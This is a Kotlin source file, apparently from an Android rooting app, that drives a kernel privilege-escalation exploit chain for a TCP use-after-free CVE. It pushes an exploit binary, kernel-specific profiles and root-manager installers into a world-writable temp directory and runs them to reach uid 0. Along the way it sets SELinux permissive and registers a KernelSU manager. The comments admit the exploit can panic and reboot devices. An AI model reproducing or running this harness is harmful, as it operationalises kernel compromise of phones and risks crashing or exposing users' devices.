package com.extractkit.app

import android.content.Context
import java.util.concurrent.LinkedBlockingQueue
import java.util.concurrent.TimeUnit
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.currentCoroutineContext
import kotlinx.coroutines.ensureActive

/**
 * 第五条链：CVE-2026-143204（TCP out-of-order-queue UAF，Use-After-Rebirth）。
 *
 * 与 53361/99491 的差别：载荷本身不是我们写的，是上游 AwesomeHyper/CVE-2026-143204
 * 的 `uar`（静态链接、无依赖、C 源）。它按 profile 里的 38 个字段干活，跑完并不退出
 * （拿到 uid0 后进 `for(;;) pause()`），所以这里不能像 53361 那样「等引擎自然结束」。
 *
 * 分工固定为（全六链统一边界）：
 *   1. run.sh（uid 2000）钉 uar/profile/stage/finalizer 四个 sha、起 `uar --profile`、转发日志；
 *   2. uar 只做提权：写原语把内核打到 uid=0 且 SELinux permissive 实测成立即停手，
 *      fork/exec 统一的 finalizer（ek_finalize.sh），自己在日志里等交接回执；
 *   3. finalizer（uid 0 子进程）按所选装载器（kopatch / lateload）注册管理器、回读强证据、
 *      恢复 enforcing 并复验，输出唯一一条 EK_FINALIZE=OK|FAIL；
 *   4. run.sh 只凭 uar.log 里的四件套（窗口实测 / finalizer OK / 交接回执 / ksu ready）给
 *      EK143204_RESULT，不读 /proc/modules、不看目录或字符串。
 *
 * 复用的是六链共用的 ksu_stage.sh（注册阶梯）与 ek_finalize.sh（装载/注册/enforce 回写），
 * 143204 目录里不再有 post.sh，也不再有链内 ksu_late_load。
 *
 * 现阶段的已知边界（真机未验证）：
 *  - profile 全部是离线从 boot 镜像生成，tested=false、verified=0；
 *  - 上游内核开 PANIC_ON_OOPS，写原语 miss 会直接重启（作者在 6.12.58 上 22 次/boot 为上限）；
 *  - phle_kobj_delta 全部置 0 ⇒ vivo 的 hooks_defend 门与 sys_exit tracepoint 只读探针整段跳过。
 */
internal object Ek143204 {

    const val DIR = "/data/local/tmp/ek143204"

    private const val UAR_ASSET = "payload/ek143204/uar"
    /** Honor 6.6.139 官方档案专用：完整上游 C 源码经 ExtractKit 边界改造后静态重建。 */
    private const val HONOR_UAR_ASSET = "payload/ek143204/uar-honor"
    private const val RUN_ASSET = "payload/ek143204/ek143204_run.sh"
    /** 与 99491/99235 共用同一份 stage（不复制，避免两处实现漂移）。 */
    private const val STAGE_ASSET = "stage/ksu_stage.sh"

    private const val UAR = "$DIR/uar"
    private const val PROFILE = "$DIR/profile.json"
    private const val RUN = "$DIR/ek143204_run.sh"
    private const val STAGE = "$DIR/ksu_stage.sh"
    private const val FINALIZE_ASSET = "stage/ek_finalize.sh"
    private const val FINALIZE = "$DIR/ek_finalize.sh"
    private const val LOADER_ASSET = "payload/ek-loader/ek-loader"
    private const val LOADER = "$DIR/ek-loader"
    private const val EXTRACTKO_ASSET = "payload/ek-extractko/ek-extractko"
    private const val EXTRACTKO = "$DIR/ek-extractko"

    /** 上游默认 1800 s 运行上限，这里留同样的窗口；真机上多数时间花在堆编排与提权原语重试。 */
    private const val DEADLINE_SEC = 1800L

    private const val EOF = "<<ek143204-eof>>"

    private fun asset(ctx: Context, name: String): ByteArray? =
        runCatching { ctx.assets.open(name).use { it.readBytes() } }.getOrNull()

    /** 只读随包官方档案并通过 75 键门；不读 filesDir 的旧格式缓存。 */
    internal fun honorProfile(ctx: Context, kernel: String): ByteArray? {
        if (!EkHonorProfile.isHonor(kernel)) return null
        val bytes = asset(ctx, EkHonorProfile.ASSET) ?: return null
        return if (EkHonorProfile.parse(bytes, kernel) != null) bytes else null
    }

    suspend fun run(
        ctx: Context,
        managerPkg: String,
        kernel: String,
        log: (String) -> Unit,
        onStage: (String) -> Unit,
        onPhase: ((RunPhase) -> Unit)? = null,
        loaderMode: String = "lateload",
    ): Outcome {
        // 新引擎的全部常量只对官方 Honor 6.6.139 g160 档案成立；其余内核仍由旧引擎处理。
        val honor = EkHonorProfile.isHonor(kernel)
        val engine = if (honor) "honor" else "legacy"
        val engineAsset = if (honor) HONOR_UAR_ASSET else UAR_ASSET
        val uar = asset(ctx, engineAsset)
            ?: return Outcome(false, "EK143204_NO_UAR", "apk 里缺少 $engineAsset")
        val runTpl = asset(ctx, RUN_ASSET)
            ?: return Outcome(false, "EK143204_NO_RUN", "apk 里缺少 $RUN_ASSET")
        val stage = asset(ctx, STAGE_ASSET)
            ?: return Outcome(false, "EK143204_NO_STAGE", "apk 里缺少 $STAGE_ASSET")
        val fin = asset(ctx, FINALIZE_ASSET)
            ?: return Outcome(false, "EK143204_NO_FINALIZE", "apk 里缺少 $FINALIZE_ASSET")
        val mode = if (loaderMode == "kopatch") "kopatch" else "lateload"
        val ekLoader: ByteArray = asset(ctx, LOADER_ASSET)
            ?: return Outcome(false, "EK143204_NO_LOADER", "apk 里缺少 $LOADER_ASSET")
        val extractor: ByteArray = asset(ctx, EXTRACTKO_ASSET)
            ?: return Outcome(false, "EK143204_NO_EXTRACTOR", "apk 里缺少 $EXTRACTKO_ASSET")
        // kopatch 绑符号与 sigclear 共用这张全符号表；本机标定过就优先用本机那份。
        val ksToken = Ek143204Table.tokenOf(kernel) ?: "local"
        val ksyms: ByteArray = EkKsyms.resolve(ctx, kernel, ksToken)
            ?: return Outcome(false, "EK143204_NO_SYMS", "apk/标定里没有 $ksToken 的全符号表")
        if (managerPkg.isBlank()) {
            return Outcome(false, "EK143204_NO_MANAGER", "没有根管理器包名，装不了 ksud")
        }

        // Honor g160 用完整 C 源，只吃自己的 75 键档案；其余 release 仍先本地 legacy 再旧表。
        // 所有来源都只认 uname -r 全串相等 —— 上游 profile.c 就是 strcmp，近似匹配会被它自己拒跑。
        val hit = if (honor) null else Ek143204Table.forRelease(kernel)
        val localProf = if (honor) null else Ek143204Store.bytesFor(ctx, kernel)
        val profLabel: String
        val prof: ByteArray = when {
            honor -> {
                val official = honorProfile(ctx, kernel)
                    ?: return Outcome(false, "EK143204_HONOR_PROFILE", "143204：Honor 官方 75 键档案缺失、损坏或与 $kernel 不匹配")
                profLabel = "Honor 官方源档案 · " + kernel
                official
            }
            localProf != null -> {
                profLabel = "本机标定 · " + Ek143204Store.releaseIn(localProf).orEmpty().take(40)
                localProf
            }
            hit != null -> {
                profLabel = Ek143204Table.tokenOf(hit.release) + "（" + Ek143204Table.pretty(hit) + "）· " +
                    Ek143204Table.statusLabel(hit)
                asset(ctx, Ek143204Table.assetPath(hit))
                    ?: return Outcome(false, "EK143204_NO_PROFILE", "apk 里缺少 " + Ek143204Table.assetPath(hit))
            }
            else -> return Outcome(
                false,
                "EK143204_NO_KERNEL",
                "143204：" + Ek143204Table.summary() + "；这台（$kernel）不在表内，本机也还没标定出它的 profile。" +
                    "换一台表内的内核，或者去「标定」页导入这颗内核的 boot.img 现场生成一份",
            )
        }

        // 四个字节钉：run.sh（uid 2000）在起 uar 之前逐个 sha256 比对；改了文件就对不上。
        val run = renderRun(
            String(runTpl, Charsets.UTF_8),
            uarSha = sha256Hex(uar),
            profileSha = sha256Hex(prof),
            stageSha = sha256Hex(stage),
            finalizeSha = sha256Hex(fin),
        ).toByteArray(Charsets.UTF_8)

        log("· ek143204: 内核 $kernel → profile $profLabel · 引擎 $engine")
        log("· ek143204: uar ${uar.size} B / profile ${prof.size} B / run ${run.size} B / stage ${stage.size} B / finalizer ${fin.size} B")
        log("· ek143204: 管理器 $managerPkg（装载器 $mode；注册走 stage/ksu_stage.sh，与其余五链同一份）")
        log("· ek143204: 全符号表 " + ksyms.size + " B（kopatch / 装载器清零共用）")

        // 与 53361 同样的理由：$DIR 必须 0777（uid0 子进程无 CAP_DAC_OVERRIDE），
        // 于是靠 run.sh 里那四个字面量 sha 钉住被 exec 的字节。
        onPhase?.invoke(RunPhase.PREPARE)
        val (mk, mkOut) = Shell.exec(
            "echo id-probe; id; mkdir -p $DIR $DIR/ksyms && chmod 777 $DIR $DIR/ksyms; " +
                "ls -ldn $DIR 2>&1; df -h /data 2>/dev/null | tail -n 1; " +
                "grep -c ^processor /proc/cpuinfo 2>/dev/null",
        )
        log("· ek143204: 预检 " + mkOut.trim().replace("\n", " | "))
        if (mk != 0) return Outcome(false, "EK143204_NO_DIR", "mkdir $DIR failed: $mkOut")

        val pushes = mutableListOf(
            Triple(UAR, uar, true),
            Triple(PROFILE, prof, false),
            Triple(RUN, run, true),
            Triple(STAGE, stage, true),
            Triple(FINALIZE, fin, true),
        )
        pushes.add(Triple(LOADER, ekLoader, true))
        pushes.add(Triple(EXTRACTKO, extractor, true))
        val symsPath = "$DIR/ksyms/" + EkKsyms.fileName(ksToken)
        pushes.add(Triple(symsPath, ksyms, false))
        log("· ek143204: 符号表 " + ksyms.size + " B -> " + symsPath)
        val ens = Shell.ensureFiles(pushes)
        if (ens.rc != 0) return Outcome(false, "EK143204_PUSH_FAILED", ens.why)
        if (ens.pushed == 0) log("· ek143204: 复用设备上已有的 " + ens.skipped + " 个文件（字节一致，未重推）")
        log("✓ 就位：" + pushes.size + " 个文件（" + DIR + "，本轮新推 " + ens.pushed + "）")

        onPhase?.invoke(RunPhase.EXEC)
        val symsEnv = "EXTRACTKIT_SYMS=" + shellWord(symsPath) + " "
        val cmd = symsEnv + "EK143204_MGR=" + shellWord(managerPkg) + " EK143204_DIR=" + DIR +
            " EK143204_LOADER=" + mode + " EK143204_ENGINE=" + engine +
            " EK143204_TIMEOUT=" + (DEADLINE_SEC - 60) + " sh $RUN"
        val session = Shell.stream(cmd, tracked = true)
            ?: return Outcome(false, "EK143204_NO_SHELL", Shell.error() ?: "UserService 未连接")

        val queue = LinkedBlockingQueue<String>()
        val readError = java.util.concurrent.atomic.AtomicReference<String?>(null)
        val reader = Thread {
            try {
                val br = java.io.BufferedReader(java.io.InputStreamReader(session.input, Charsets.UTF_8))
                while (true) {
                    val line = br.readLine() ?: break
                    queue.put(line)
                }
            } catch (t: Throwable) {
                readError.set(t.toString())
            } finally {
                runCatching { queue.put(EOF) }
            }
        }.apply {
            isDaemon = true
            name = "ek143204-reader"
            start()
        }

        var result = ""
        val notes = StringBuilder()
        val deadline = System.currentTimeMillis() + DEADLINE_SEC * 1000L
        var timedOut = false
        var eof = false
        try {
            while (true) {
                currentCoroutineContext().ensureActive()
                val line = queue.poll(150, TimeUnit.MILLISECONDS)
                if (line == null) {
                    if (System.currentTimeMillis() > deadline) {
                        timedOut = true
                        break
                    }
                    continue
                }
                if (line == EOF) {
                    eof = true
                    if (readError.get() != null) log("! ek143204: log reader failed: " + readError.get())
                    break
                }
                log(line)
                when {
                    line.startsWith("EK143204_RESULT=") -> {
                        result = line.removePrefix("EK143204_RESULT=")
                        break
                    }
                    line.startsWith("EK143204_") -> notes.appendLine(line)
                    line.startsWith("· 等待") -> onStage("143204 载荷运行中" + line.removePrefix("· 等待").substringBefore("："))
                    line.contains("EK-FINAL") -> onStage("143204 统一收尾")
                }
            }
        } finally {
            cleanupQuietly { reader.interrupt() }
            val cleanEof = eof && readError.get() == null
            // 引擎在 uid=0 后驻留保活危险对象，shell 已给出裁决时不能 terminate 驻留进程；
            // 只关闭本地会话。真正的失败只能来自裁决缺失或 finalizer 的明确失败行。
            if (result.isNotEmpty() || cleanEof) cleanupQuietly { session.close() } else cleanupQuietly { session.terminate() }
        }

        readError.get()?.let {
            return Outcome(false, "EK143204_READ_ERROR", "log reader failed before clean EOF: $it\n" + LogFmt.tailLines(notes.toString()))
        }
        if (result.isEmpty()) {
            val why = if (timedOut) "timeout after $DEADLINE_SEC s" else "no EK143204_RESULT line"
            return Outcome(false, "EK143204_NO_VERDICT", why + "\n" + LogFmt.tailLines(notes.toString()))
        }
        val layers = ChainVerdict.parse(result)
        val ok = layers.ok
        val detail = buildString {
            appendLine("ek143204 verdict: $result")
            append(LogFmt.tailLines(notes.toString()))
        }.trim()
        if (!ok) log("! ek143204: $result")
        val failCode = result.trim().substringBefore(' ')
        val stageName = if (ok) "EK143204_OK" else "EK143204_" + failCode.uppercase().replace("-", "_").take(24)
        return Outcome(
            ok,
            stageName,
            detail,
            verify = (listOf("EK143204_MGR=" + layers.mgrState) + notes.toString().lines().filter { it.startsWith("EK143204_") }).takeLast(12),
        )
    }

    /** 只填四个 sha 占位符；模板里每一处都是 `VAR=__X_SHA__`，故只接受 64 位小写 hex。 */
    internal fun renderRun(template: String, uarSha: String, profileSha: String, stageSha: String, finalizeSha: String): String =
        template
            .replace("__UAR_SHA__", hashWord(uarSha))
            .replace("__PROFILE_SHA__", hashWord(profileSha))
            .replace("__STAGE_SHA__", hashWord(stageSha))
            .replace("__FINALIZE_SHA__", hashWord(finalizeSha))

    private fun hashWord(v: String): String =
        if (v.length == 64 && v.all { (it in '0'..'9') || (it in 'a'..'f') }) v else ""

    private fun sha256Hex(bytes: ByteArray): String {
        val md = java.security.MessageDigest.getInstance("SHA-256")
        return md.digest(bytes).joinToString("") { b -> "%02x".format(b.toInt() and 0xff) }
    }

    private fun shellWord(v: String): String =
        if (v.all { it.isLetterOrDigit() || it == '.' || it == '_' || it == '-' }) v
        else "'" + v.replace("'", "'\\''") + "'"

    private inline fun cleanupQuietly(block: () -> Unit) {
        try {
            block()
        } catch (ce: CancellationException) {
            throw ce
        } catch (_: Throwable) {
        }
    }
}
